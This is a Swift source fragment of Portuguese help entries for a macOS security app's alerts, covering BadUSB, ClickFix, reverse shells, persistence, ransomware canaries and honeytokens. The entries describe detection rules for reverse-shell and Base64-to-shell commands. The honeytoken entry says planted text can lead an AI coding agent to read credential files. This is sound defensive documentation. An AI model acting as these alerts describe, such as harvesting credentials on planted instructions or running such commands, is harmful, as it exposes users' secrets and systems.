                4. Continue a usar a rede apenas se tiver a certeza de que é um falso positivo, por exemplo logo após reiniciar o router de casa.
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ Possível rede Wi-Fi gémea maligna detetada",
                summary: "Aparece quando o nome (SSID) do Wi-Fi a que se ligou se assemelha muito a uma rede já usada anteriormente. Pode tratar-se de um ponto de acesso falso malicioso (gémeo maligno).",
                details: """
                • Causa: um atacante configura um ponto de acesso falso cujo nome difere do legítimo apenas por um ou dois carateres para atrair pessoas. A aprendizagem do histórico de rede (feat_network_history_guard) avalia isto com base na distância de edição em relação aos nomes aprendidos e no hardware de gateway diferente.
                • Controlo de falsos positivos: nomes curtos e SSID adicionais difundidas pelo mesmo hardware de gateway não o acionam.
                • Defesa automática: apenas notificação. Sendo uma rede não registada, aplica-se o nível de Proteção predefinida em viagem.
                """,
                recommendation: """
                1. Não inicie sessão nem introduza informações pessoais neste Wi-Fi.
                2. Confirme o nome oficial da rede (avisos na loja ou no escritório) e desligue-se se não corresponder.
                3. Se precisar de continuar a usá-la, ligue o túnel VPN.
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ Ligado a um Wi-Fi não cifrado",
                summary: "Aparece quando entra numa rede Wi-Fi aberta sem palavra-passe nem cifragem (WPA2 / WPA3), ou numa rede WEP antiga.",
                details: """
                • Causa: a ligação sem fios não está cifrada, pelo que qualquer pessoa nas proximidades pode intercetar o tráfego.
                • Defesa automática: se a rede não estiver registada, a Proteção predefinida em viagem (inicialmente Bloqueio máximo) bloqueia as ligações de entrada e os serviços de partilha.
                """,
                recommendation: """
                1. Se possível, ligue o túnel VPN ou mude para uma ligação fiável como a partilha de ligação.
                2. Evite iniciar sessão ou introduzir informações pessoais em sites que não sejam HTTPS.
                3. Confirme no menu que o nível de proteção é Bloqueio máximo.
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 Porta de escuta desconhecida bloqueada automaticamente",
                summary: "Aparece quando um programa que antes não estava exposto começou a expor uma porta à LAN em 0.0.0.0 e o acesso a partir do exterior foi bloqueado automaticamente (é mostrado «Porta de escuta desconhecida detetada (bloqueio falhado)» se o bloqueio não for bem-sucedido).",
                details: """
                • Causa: o arranque de um servidor de desenvolvimento (Next.js, Vite, Python, Docker), uma app de receção LAN como o LocalSend ou o Syncthing a arrancar pela primeira vez, ou uma backdoor ou app maliciosa a começar a escutar.
                • Defesa automática: o pf bloqueia apenas o acesso externo (o próprio Mac e o localhost podem continuar a usá-la). Os daemons do sistema do macOS são excluídos.
                """,
                recommendation: """
                1. Verifique se reconhece o nome do processo, o PID e a porta mostrados na notificação (também visíveis em «Portas expostas publicamente»).
                2. Se for o seu próprio servidor ou uma app de receção LAN, permita-o com o botão «Permitir» da notificação ou a partir do ecrã de auditoria de portas. Ficará permitido de forma permanente a partir daí.
                3. Para servidores de desenvolvimento, reiniciar vinculado a `127.0.0.1` é a opção mais segura.
                4. Se não o reconhecer, mantenha-o bloqueado, feche o processo e execute a auditoria de segurança e uma verificação antivírus.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 Serviço de base de dados não autenticado exposto externamente",
                summary: "Aparece quando um serviço frequentemente sem autenticação por predefinição (Redis, MongoDB, Memcached, Elasticsearch) fica exposto à LAN sem proteção de firewall.",
                details: """
                • Causa: um serviço de base de dados ou de backend foi iniciado em 0.0.0.0 enquanto o nível de proteção atual permite ligações de entrada. Qualquer pessoa na mesma rede poderá conseguir ler ou escrever os dados.
                • Defesa automática: apenas notificação (Pro), não repetida para a mesma porta.
                """,
                recommendation: """
                1. Mude o endereço de escuta do serviço para `127.0.0.1` ou ative a autenticação.
                2. Se não conseguir corrigir de imediato, abra a porta em «Portas expostas publicamente» e escolha «🛡️ Auditoria de segurança da porta…» → «Isolar porta».
                3. Use o Bloqueio máximo em redes públicas.
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ Teclado não autorizado / ligação BadUSB detetada",
                summary: "A notificação e a janela de aprovação que aparecem quando um novo teclado USB fora da lista de permissões (ou um dispositivo que se faz passar por um, como um cabo modificado) é ligado e as suas teclas são bloqueadas até ser aprovado.",
                details: """
                • Causa: a ligação de um novo teclado externo ou de uma base de ancoragem, ou de um dispositivo de injeção de teclas como um Rubber Ducky.
                • Defesa automática: apenas as teclas desse dispositivo são bloqueadas (os outros teclados continuam a funcionar). A janela «⚠️ Dispositivo USB / teclado desconhecido detetado» pede aprovação.
                """,
                recommendation: """
                1. Se for um teclado de confiança que ligou você mesmo, clique em «Confiar e permitir». Será adicionado à lista de permissões e a entrada será ativada.
                2. Se não o reconhecer, ou surgir sem ter ligado nada, clique em «Rejeitar e manter bloqueado» e desligue o dispositivo.
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 Este teclado apresenta sinais de digitação automatizada (guionizada)",
                summary: "Aparece quando um teclado em espera de aprovação envia teclas a intervalos demasiado rápidos e demasiado uniformes para um humano. É muito provável uma injeção automatizada de comandos (ataque BadUSB).",
                details: """
                • Causa: um Rubber Ducky, Flipper Zero, Arduino/Digispark ou semelhante tentou escrever comandos pré-carregados a alta velocidade. Determinado pela análise do ritmo de digitação: após pelo menos 5 intervalos, uma média de 12 ms ou menos, ou de 45 ms ou menos com uma uniformidade muito elevada.
                • Defesa automática: as teclas do dispositivo já estavam bloqueadas antes da aprovação e nunca chegaram ao Mac. Este aviso apenas acrescenta provas para a sua decisão.
                """,
                recommendation: """
                1. Escolha sempre «Rejeitar e manter bloqueado» na janela de aprovação.
                2. Desligue o dispositivo de imediato e verifique a sua proveniência (uma pen USB encontrada, um cabo oferecido, etc.).
                3. Como precaução, execute a auditoria de segurança e reveja os registos de início automático.
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 Armazenamento USB montado só de leitura / 🔌 Armazenamento USB não permitido ejetado",
                summary: "Aparece quando uma unidade USB ou disco externo fora da lista de permissões é ligado e foi montado só de leitura à espera da sua aprovação porque a extensão do sistema não está em execução, ou foi ejetado.",
                details: """
                • Causa: foi ligado um dispositivo de armazenamento não registado. Isto evita o roubo de dados e a introdução de ficheiros maliciosos.
                • Defesa automática: aparece a caixa de diálogo «Permitir o armazenamento USB «…»?» e o dispositivo não é montado até responder (se a extensão do sistema não estiver em execução, volta a ser montado só de leitura). Escolher Ejetar ejeta-o e envia «Armazenamento USB não permitido ejetado».
                """,
                recommendation: """
                1. Se for o seu dispositivo, escolha «Permitir leitura/escrita» ou «Permitir só de leitura». Será adicionado à lista de permissões e aplicado automaticamente da próxima vez.
                2. Se não o reconhecer, escolha «Ejetar».
                3. Pode alterar a lista de permissões mais tarde em «Definições de proteção USB / BadUSB…».
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 Malware detetado em armazenamento USB",
                summary: "Aparece quando a verificação do ClamAV executada antes de um dispositivo de armazenamento USB ser ligado em leitura/escrita encontra ficheiros infetados.",
                details: """
                • Causa: existem ficheiros infetados na unidade USB.
                • Defesa automática: o volume é ejetado de imediato para que o Mac não fique infetado.
                """,
                recommendation: """
                1. Formate ou desinfete a unidade num ambiente seguro separado antes de a voltar a usar.
                2. Execute uma verificação rápida ou uma verificação de pasta com o ClamAV para garantir que o próprio Mac não está infetado.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 Proteção de links: ligação bloqueada",
                summary: "Aparece quando a Proteção de links bloqueou automaticamente uma ligação a um site suspeito de burla ou phishing (presente na lista de ameaças, ou homógrafo de marca).",
                details: """
                • Causa: um link de e-mail ou de redes sociais, um anúncio, ou uma app tentou ligar-se a um domínio de burla conhecido.
                • Defesa automática: a extensão do sistema descarta a ligação, ou a alternativa via hosts resolve o domínio para 0.0.0.0, independentemente do navegador ou da app.
                """,
                recommendation: """
                1. Se não era esperado, não é necessário mais nada; não introduza informações nessa página.
                2. Se um site legítimo de que precisa foi bloqueado por engano, use «Permitir uma vez (5 min)» na notificação.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ Proteção de links: ligação em espera",
                summary: "No modo Aviso, a notificação e o painel em primeiro plano que aparecem quando uma ligação a um site suspeito de personificação de marca ou burla foi pausada enquanto decide se a permite.",
                details: """
                • Causa: uma ligação a um domínio que aciona um aviso (personificação de subdomínio, TLD de alto risco, etc.).
                • Defesa automática: a ligação é pausada à espera da sua resposta. Sem resposta em cerca de 8 segundos, é bloqueada (falha de forma fechada). Esse resultado não é guardado em cache, pelo que a próxima visita voltará a perguntar. As respostas que der são memorizadas.
                """,
                recommendation: """
                1. Se a abriu de propósito e confia no site, escolha «Permitir».
                2. Se não a reconhecer ou não tiver a certeza, escolha «Bloquear» ou simplesmente aguarde (será bloqueada automaticamente).
                3. Se foi bloqueada por engano, recarregue a página para voltar a ser perguntado.
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 Link perigoso / phishing suspeito (Verificação de segurança de links)",
                summary: "Aparece quando a Verificação de segurança de links (ou `audit_url_safety`) considera um URL perigoso devido a homógrafos, um subdomínio falsificado, um TLD de alto risco, e semelhantes.",
                details: """
                • Verificações: carateres homógrafos (Punycode), subdomínios que imitam grandes empresas, TLD comuns em phishing, HTTP não cifrado, endereços IP em bruto, e mais.
                • Pontuação: abaixo de 50 é perigoso; entre 50 e 79 é cautela.
                """,
                recommendation: """
                1. Não abra o link.
                2. Elimine a mensagem e comunique-a à sua equipa de segurança, se aplicável.
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ Auxiliar não ligado",
                summary: "Aparece quando não é possível estabelecer a comunicação XPC com a ferramenta auxiliar privilegiada (RoamSwitchHelper).",
                details: """
                • Causa: a execução em segundo plano não está aprovada em Início de sessão e extensões, o auxiliar parou após uma atualização do macOS, ou a app está fora da pasta Aplicações (em Transferências ou dentro da imagem de disco).
                • Impacto: operações que necessitam de permissões root (mudar o nível de proteção, contenção Air-Gap, definições DNS, monitorização de ficheiros críticos, etc.) não podem ser executadas.
                """,
                recommendation: """
                1. Escolha «⚠️ Aprovar o auxiliar…» no menu para abrir os passos de aprovação.
                2. Em Definições do Sistema → Geral → Início de sessão e extensões, ative o RoamSwitchHelper em Permitir em segundo plano.
                3. Assegure-se de que o RoamSwitch está na pasta Aplicações.
                4. Se isso não resolver o problema, siga faq_helper_troubleshooting.
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Aviso de degradação da segurança do Mac",
                summary: "Enviado pela patrulha autónoma quando a pontuação de segurança desce abaixo de 80 ou 4 ou mais pontos falham (Pro).",
                details: """
                • Causa: uma alteração nas definições ou no ambiente, como desativar o FileVault ou a firewall, uma porta perigosa exposta, ou uma proteção parada.
                • Critérios: pontuação abaixo de 80, ou 4 ou mais pontos em falha.
                • Frequência: enquanto o estado se mantém, não aparece em cada arranque nem em cada verificação de 4 em 4 horas. Aparece quando um ponto passa a falhar, quando a pontuação é inferior à do último aviso, ou uma vez por dia. Um estado recuperado recomeça a contagem.
                """,
                recommendation: """
                1. Use «Abrir relatório de auditoria completo» no menu (ou use a ferramenta MCP `get_security_report`).
                2. Resolva os pontos marcados com ⚠️ seguindo os passos de correção mostrados.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ Vulnerabilidades por corrigir com elevada probabilidade de exploração",
                summary: "Enviado quando o ponto de auditoria «Vulnerabilidades com elevada probabilidade de exploração (software instalado)» volta a falhar, e de novo ao fim de um dia enquanto continuar a falhar (Pro; os utilizadores Free veem-no no histórico de notificações).",
                details: """
                • Causa: um pacote instalado com o Homebrew ou o PHP ainda tem, numa versão afetada, uma vulnerabilidade que a CISA confirmou como explorada (KEV) ou com EPSS igual ou superior a 90 %.
                • Intervalo: verificação de hora a hora. Enviado quando surge uma nova vulnerabilidade e uma vez por dia enquanto se mantiverem as mesmas.
                """,
                recommendation: """
                1. Confirme os nomes do aviso em «Vulnerabilidades com elevada probabilidade de exploração (software instalado)» no relatório de auditoria («Abrir relatório de auditoria completo» no menu, ou ferramenta MCP `get_security_report`).
                2. Atualize os pacotes do Homebrew executando `brew upgrade` no Terminal. Reinstale o PHP que não veio do Homebrew.
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsPtPTMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 Ficheiro descarregado perigoso colocado em quarentena",
                summary: "Aparece quando um ficheiro guardado a partir de um navegador, Mail ou uma app de chat continha uma ameaça e foi movido para o cofre de quarentena (é mostrado «quarentena falhada» se a movimentação não for bem-sucedida).",
                details: """
                • Causa: o ficheiro descarregado continha malware, um trojan, um reverse shell ou semelhante.
                • Defesa automática: movido para `~/Library/Application Support/RoamSwitch/Quarantine/` para que não possa ser executado. Se a verificação de assinatura estática o assinalou mas o ClamAV não, a notificação menciona um possível falso positivo.
                """,
                recommendation: """
                1. Se a quarentena for bem-sucedida, o ficheiro não pode ser executado.
                2. Abra «📦 Gerir ficheiros em quarentena…» e escolha «Eliminar permanentemente» se não o reconhecer.
                3. Use «Restaurar» ou «Excluir e restaurar» apenas para falsos positivos certos.
                4. Se a quarentena falhar, elimine manualmente o ficheiro no caminho indicado na notificação.
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 Assinatura de teste EICAR detetada (inofensiva) — registada apenas no histórico de notificações",
                summary: "Explica como é tratado o ficheiro de teste EICAR inofensivo usado para verificar software antivírus. Não é uma ameaça real, pelo que não aparece nenhum aviso e nada é colocado em quarentena nem bloqueado; é apenas registado no histórico de notificações.",
                details: """
                • Aplica-se a: Proteção Web e E-mail, verificações rápidas/de pasta do ClamAV, e a verificação agendada da patrulha da mesma forma.
                • Comportamento: o ficheiro permanece onde está. «Assinatura de teste EICAR detetada (inofensiva)» é registada em «🔔 Histórico de notificações…».
                • Motivo: avisos para itens que não são ameaças enterrariam os alertas verdadeiramente importantes.
                """,
                recommendation: """
                1. Não é necessária nenhuma ação. Se colocou o ficheiro para fins de teste, elimine-o depois de confirmar o resultado.
                2. Pode confirmar que a verificação funciona verificando este registo no histórico de notificações.
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ Deteção de descarga de um modelo de IA em formato Pickle",
                summary: "Aparece quando é descarregado um ficheiro de modelo de IA `.pkl` / `.pickle` / `.pt`. O formato Pickle pode executar código arbitrário apenas por ser carregado.",
                details: """
                • Causa: um ficheiro de modelo foi guardado do Hugging Face, Civitai ou semelhante.
                • Defesa automática: apenas um aviso (o ficheiro não é colocado em quarentena).
                """,
                recommendation: """
                1. Não carregue modelos a menos que provenham de uma fonte oficial de confiança.
                2. Quando possível, use o mesmo modelo em formato `.safetensors` ou `.gguf`.
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨 DEFESA AUTOMÁTICA CRÍTICA: atividade de ransomware bloqueada",
                summary: "A notificação urgente e a janela de emergência que aparecem quando um ficheiro-isco (canário) foi modificado, eliminado ou renomeado e foram acionados a contenção Air-Gap, a recusa das ligações de entrada de partilha e a pausa do processo suspeito.",
                details: """
                • Causa: um processo como um ransomware a tentar cifrar ou destruir ficheiros nas suas pastas de utilizador (ou a execução de uma simulação).
                • Defesa automática: todo o tráfego cortado mais o Wi-Fi desligado, as ligações de entrada ao SMB / Partilha de ecrã recusadas, e o processo suspeito colocado em pausa (SIGSTOP). A janela de emergência mostra se o corte foi bem-sucedido, o processo suspeito, e os ficheiros que possam ter sido afetados. O início de sessão remoto (SSH) continua ativo durante o isolamento; o bloqueio total do pf descarta as ligações vindas de outros computadores.
                • A notificação «Detetadas escritas semelhantes a ransomware; a rede foi isolada» ou, enquanto o corte não for confirmado, «Detetada atividade que pode ser ransomware» (para as regras que examinam o padrão de escrita, como a deteção por entropia): nesta versão, estas regras não param nenhum processo. Apenas a rede é cortada e é avisado, pelo que o processo que escreve pode continuar a correr. A pausa descrita acima aplica-se à deteção por ficheiros-isco.
                """,
                recommendation: """
                1. Guarde o trabalho em curso e feche todas as apps suspeitas.
                2. No Monitor de Atividade, procure processos com utilização de CPU ou escritas em disco disparadas e force o fecho dos que não reconhecer.
                3. Verifique os ficheiros que possam ter sido afetados e as suas cópias de segurança (Time Machine, etc.).
                4. Assim que estiver seguro, liberte a contenção a partir da janela de emergência (a rede é restaurada, o processo em pausa é retomado, e os ficheiros-isco são regenerados).
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 O XProtect detetou malware — rede cortada automaticamente",
                summary: "A janela de emergência e a notificação que aparecem quando o XProtect / XProtect Remediator da Apple condenou um ficheiro como malware e a desconexão automática ligada ao XProtect acionou a contenção Air-Gap.",
                details: """
                • Causa: o motor anti-malware da Apple determinou que um ficheiro que descarregou ou executou era malicioso.
                • Defesa automática: todo o tráfego cortado, Wi-Fi desligado e ligações já abertas cortadas. Uma deteção do XProtect é de confiança alta, pelo que não é restaurada ao fim de 10 minutos: após até 1 hora de corte total passa para um modo degradado (sem novas ligações de saída) até o libertar. São registados o processo detetor, a categoria e a mensagem de deteção da Apple.
                """,
                recommendation: """
                1. Identifique os ficheiros ou apps que acabou de descarregar ou executar e elimine-os.
                2. Execute uma verificação do ClamAV e a auditoria de segurança, e verifique os registos de início automático (LaunchAgents) à procura de algo suspeito.
                3. Assim que estiver seguro, liberte a contenção a partir da janela de emergência.
                4. O estado também está disponível através da ferramenta MCP `get_runtime_threat_status`.
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ O Gatekeeper impediu a execução de uma app não assinada",
                summary: "Um registo de que o Gatekeeper do macOS impediu o arranque de uma app sem assinatura nem notarização. Não é notificado; fica apenas no histórico de notificações (aparecia sempre que uma ferramenta de desenvolvimento era executada e não podia ser avaliado pelo conteúdo). Sem corte automático.",
                details: """
                • Causa: tentou abrir uma app não assinada proveniente da internet ou a sua própria compilação de desenvolvimento.
                • Defesa automática: nenhuma (apenas no histórico de notificações). A desconexão ligada ao XProtect só se aciona quando o XProtect deteta realmente malware.
                """,
                recommendation: """
                1. Se a reconhecer (por exemplo a sua própria compilação), não é necessária nenhuma ação.
                2. Caso contrário, verifique a autoridade de assinatura com «Verificar segurança de ficheiro/app…» e elimine-a se suspeitar.
                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 Execução de comando suspeito detetada / ⚠️ Comando suspeito detetado na área de transferência",
                summary: "Aparece quando um comando correspondente à técnica ClickFix foi executado no Terminal (detetado a partir do histórico da shell) ou copiado para a área de transferência.",
                details: """
                • Causa: foi levado a uma falsa verificação ou a uma falsa página de erro que dizia «execute este comando para resolver». São assinaladas as frases de reverse shell e o conteúdo descodificado em Base64 canalizado diretamente para uma shell ou para o osascript.
                • Defesa automática (executado no Terminal, Pro, desligada por predefinição): contenção Air-Gap (o Wi-Fi não é desligado), restaurada automaticamente no máximo em 10 minutos. Se o URL do comando corresponder a um instalador oficial conhecido (rustup, Docker, Homebrew, uv/astral, deno, bun ou nvm), é enviado apenas um alerta informativo em vez de cortar a rede.
                • Defesa automática (copiado, ativa por predefinição): a área de transferência é limpa de imediato.
                """,
                recommendation: """
                1. Se apenas o copiou, feche essa página web e não cole nem execute nada.
                2. Se o executou, verifique se o seu porta-chaves, as palavras-passe guardadas no navegador e as suas carteiras de criptomoedas estão seguros, e mude palavras-passe importantes a partir de outro dispositivo de confiança.
                3. Verifique os registos de início automático (LaunchAgents / Daemons) à procura de algo suspeito e execute uma verificação do ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 Novo registo de início automático detetado",
                summary: "Aparece quando um novo LaunchAgent / LaunchDaemon foi registado e considerado suspeito (inicia diretamente um interpretador de scripts, tem uma assinatura inválida, etc.).",
                details: """
                • Causa: malware como um ladrão de informação a registar-se para sobreviver a reinícios, ou um instalador de app a adicionar um.
                • Defesa automática: apenas notificação (o próprio registo não pode ser impedido). A notificação mostra o caminho do plist e o motivo.
                """,
                recommendation: """
                1. Verifique se acabou de instalar você mesmo uma app. Nesse caso, não é necessária nenhuma ação.
                2. Caso contrário, elimine o plist mostrado na notificação e o script ou app que este inicia.
                3. Reinicie o Mac depois e execute uma verificação do ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 Foi detetada uma entrada suspeita num local que é executado automaticamente",
                summary: "Mostrado quando surge uma linha suspeita num ficheiro de arranque da shell (como o `.zshrc`), no `~/.ssh/rc`, num script periódico, num hook do git ou num script de Folder Actions, ou quando é definido um hook de início ou fim de sessão suspeito.",
                details: """
                • Causa: malware, como um infostealer, que se escreve para correr em cada início de sessão ou arranque, ou o utilizador ou uma ferramenta que usa editou o ficheiro.
                • Defesa automática: apenas notificação (a escrita em si não pode ser impedida). A notificação mostra o caminho do ficheiro, a linha suspeita e o motivo.
                """,
                recommendation: """
                1. Verifique se acabou de editar esse ficheiro ou de instalar uma ferramenta. Se sim, não é preciso fazer nada.
                2. Se não, elimine a linha mostrada na notificação. No caso de um hook de início ou fim de sessão, retire a própria definição do hook.
                3. Elimine também o programa chamado por essa linha, reinicie o Mac e execute uma verificação do ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 Foi detetada uma suspeita de shell reverso",
                summary: "A entrada e a saída de uma shell ou intérprete estão ligadas a uma ligação a um servidor externo. Um atacante pode estar a controlar este Mac remotamente.",
                details: """
                • O que o aviso mostra: o caminho e o PID do programa, o endereço do destino, o processo pai e a linha de comandos.
                • Causas habituais: o script de instalação de um pacote malicioso, um comando ClickFix colado depois de uma falsa página de erro, ou um comando executado por um agente de IA induzido em erro. Também pode disparar com uma ferramenta legítima de controlo remoto que entrega uma shell a um servidor externo.
                • Resposta automática: só aviso. Nem o processo nem a rede são parados.
                """,
                recommendation: """
                1. Leia o caminho, o processo pai e o comando do aviso e verifique se foi uma ação sua.
                2. Se não o reconhecer, desligue o Wi-Fi ou retire o cabo e termine o processo.
                3. Descubra de onde foi iniciado (processo pai, comando executado pouco antes, registo do gravador de execução de processos = feat_exec_recorder) e altere as credenciais que possam ter sido divulgadas.
                4. Se for uma utilização que reconhece, permita-a com «Adicionar a última deteção de shell reverso à lista de permitidos…».
                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 As definições de rede são diferentes das anteriores",
                summary: "Os servidores DNS, o router ou a configuração automática de proxy (PAC) distribuídos pela rede ligada são diferentes do que essa mesma rede deu antes. É possível um servidor DHCP falso ou um ataque de intermediário com WPAD.",
                details: """
                • O que o aviso mostra: o nome da rede e o servidor DNS, o router ou o anfitrião PAC que não tinha sido visto antes, ou que o WPAD foi ativado.
                • Um servidor DNS adicionado às definições guardadas de um serviço (mostrado com o nome do serviço): foi escrito por `networksetup -setdnsservers` ou pelo painel Rede, por si, por um administrador ou por um programa, e não se consegue saber qual. Se não foi você, reponha os servidores DNS em Definições do Sistema > Rede.
                • Causas inofensivas: um router trocado, uma mudança de operador ou de definições; um administrador que alterou definições numa rede de empresa ou escola.
                • Resposta automática: só aviso. Nenhuma definição é alterada e nenhum tráfego é bloqueado. O mesmo aviso é enviado uma só vez.
                """,
                recommendation: """
                1. Se sabe que mudou de router ou de operador, aceite com «Atualizar a referência das definições de rede para o estado atual…».
                2. Caso contrário, deixe de usar essa rede e mude para uma ligação de confiança, como os dados móveis.
                3. Se o WPAD foi ativado, desative a «deteção automática de proxy» em Definições do Sistema > Rede > a sua ligação > Detalhes > Proxies.
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ Configuração de contentor Docker de risco detetada",
                summary: "Avisa-o de que acabou de arrancar um contentor com `--privileged` ou com `docker.sock` montado.",
                details: """
                • Causa: contentores privilegiados e montagens do socket do Docker permitem que um contentor controle o anfitrião, criando um risco de fuga do contentor.
                • Defesa automática: nenhuma (apenas notificação).
                """,
                recommendation: """
                1. Se for intencional (por exemplo, um agente de monitorização), não é necessária nenhuma ação.
                2. Caso contrário, verifique o contentor com `docker ps` e `docker inspect` e pare-o.
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 Adulteração de ficheiro crítico do sistema detetada",
                summary: "Aparece quando é detetada uma alteração, eliminação ou novo ficheiro entre ficheiros críticos como sudoers, a configuração SSH, PAM, hosts, ou o authorized_keys do root.",
                details: """
                • Causa: uma alteração de configuração feita por um administrador (`sudo visudo`, edição das definições SSH), uma alteração feita por software, ou um atacante a escalar privilégios ou a instalar uma backdoor.
                • Defesa automática: apenas notificação. O novo estado nunca é aceite automaticamente como legítimo.
                • Relacionado: «A deteção de adulteração de ficheiros críticos não está a funcionar» significa que as verificações têm falhado repetidamente porque não foi possível contactar o auxiliar privilegiado.
                • Pista SSH: a notificação acrescenta as sessões SSH iniciadas no mesmo período (desde 30 minutos antes da alteração): origem, conta, método de autenticação e se a sessão ainda está aberta. É apenas uma pista baseada na coincidência de horas e não indica se essa sessão alterou o ficheiro (este Mac não regista que processo escreveu nele). Se não foi encontrado nenhum início de sessão SSH, indica-o.
                """,
                recommendation: """
                1. Verifique se foi você ou um administrador a alterar os ficheiros mostrados na notificação.
                2. Caso contrário, procure entradas `NOPASSWD` em `/etc/sudoers`, chaves desconhecidas em `authorized_keys` e semelhantes, e remova-as.
                3. Mude a palavra-passe de administrador e execute a auditoria de segurança.
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 Auditoria de registos: linhas de um tipo conhecido detetadas",
                summary: "Enviada pela auditoria periódica de registos quando encontra linhas cujo tipo e próximo passo são claros, como falhas de autenticação e alterações de permissões. O título mostra o tipo e o número.",
                details: """
                • Causa: escrita por tipo na linha «Causa» da notificação (por exemplo uma palavra-passe de sudo errada, um início de sessão SSH recusado ou um bloqueio do Gatekeeper).
                • Conteúdo: a conclusão, o que fazer, a causa, o programa e a sua assinatura, quando apareceu pela primeira vez, a frequência anterior desse tipo e o comando de verificação. A gravidade está fixada por tipo.
                • Defesa automática: nenhuma (apenas notificação).
                """,
                recommendation: """
                1. Se foi uma ação sua (o seu sudo, a sua falha de início de sessão), não é necessária nenhuma ação.
                2. Se não reconhece, siga a ação da notificação e veja as linhas com o respetivo comando de verificação.
                3. Em caso de dúvida, use «Copiar materiais para consulta com IA» para perguntar a um assistente de IA.
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 Chave confidencial detetada na área de transferência",
                summary: "Informa-o de que uma chave de API ou uma chave privada (OpenAI, Anthropic, GitHub, AWS, etc.) se encontra na área de transferência.",
                details: """
                • Causa: copiou uma chave de API, um token ou uma chave privada.
                • Defesa automática: apenas notificação (a área de transferência não é limpa).
                """,
                recommendation: """
                1. Tenha cuidado para não a colar por engano num site ou num chat de IA.
                2. Quando terminar, copie outro texto para a substituir.
                3. Se a partilhou por engano, revogue-a e renove-a de imediato na consola do serviço.
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 Acesso ao honeytoken de credenciais detetado",
                summary: "Avisa de que foi lido um ficheiro de credenciais-isco colocado pelo RoamSwitch (por exemplo ~/.aws/credentials).",
                details: """
                • O que a notificação mostra: o caminho do ficheiro-isco, o programa que acedeu (caminho e PID), o seu processo pai e o comando (segredos ocultados).
                • Quando não é possível identificar quem acedeu: a notificação di-lo e mostra o que foi verificado (os processos com o ficheiro aberto, o registo de execução de processos). O processo que leu já terminou com frequência; se o registo de execução estiver ativo, são listados os comandos iniciados no mesmo momento (não leram necessariamente o ficheiro). Se «Registo dos processos que abrem ficheiros» estiver ativo (janela «Registo de execução de processos»), é indicado o próprio processo que leu, com PID, pai, comando e assinatura, e as suposições são omitidas; se estiver desativado, em pausa por carga ou ainda não iniciado, a notificação di-lo.
                • Defesa automática: apenas notificação e registo (é colocado um isco relacionado; a rede não é cortada).
                • Quando foi um agente de IA a ler: se o processo que leu ou um dos seus antepassados (até oito níveis acima) for um agente de programação com IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush), o alerta indica o agente e o seu PID. A causa habitual é um texto num repositório, página ou issue lido pelo agente que lhe pedia para procurar credenciais. O alerta pede que verifique as instruções dadas ao agente e o que lhe foi dado a ler.
                """,
                recommendation: """
                1. Veja o caminho e o comando de quem acedeu e verifique se foi você a executá-lo.
                2. Se não o reconhecer, verifique a localização e a assinatura do programa, pare-o e revogue e volte a emitir as credenciais envolvidas (chaves AWS, chaves SSH, autenticação Docker, etc.).
                3. Se não se souber quem acedeu, ative o registo de execução de processos; a partir daí a notificação listará os comandos iniciados no mesmo momento (feat_exec_recorder). Para que o próprio processo que leu seja indicado, ative também na mesma janela «Registo dos processos que abrem ficheiros».
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 Falha ao cortar a rede automaticamente",
                summary: "Um aviso urgente que aparece quando foi tentado um corte de emergência (ransomware, falsificação de ARP, deteção do XProtect, ClickFix, etc.) mas não foi possível aplicar o bloqueio completo do pf.",
                details: """
                • Causa: o auxiliar privilegiado não respondeu (não aprovado, parado, ou tempo esgotado). Aparece após 3 tentativas falhadas.
                • Se o auxiliar não responder de todo, o título é «Não foi possível confirmar o corte automático da rede».
                • Estado atual: o tráfego de entrada pode estar bloqueado pela firewall de aplicações, mas o tráfego de saída não foi interrompido.
                """,
                recommendation: """
                1. Desligue o Wi-Fi de imediato ou desligue o cabo de rede.
                2. Trate da ameaça (feche processos, execute verificações).
                3. Depois, verifique o estado do auxiliar (faq_helper_troubleshooting).
                """
            ),
        ]
    }

    // MARK: - Settings

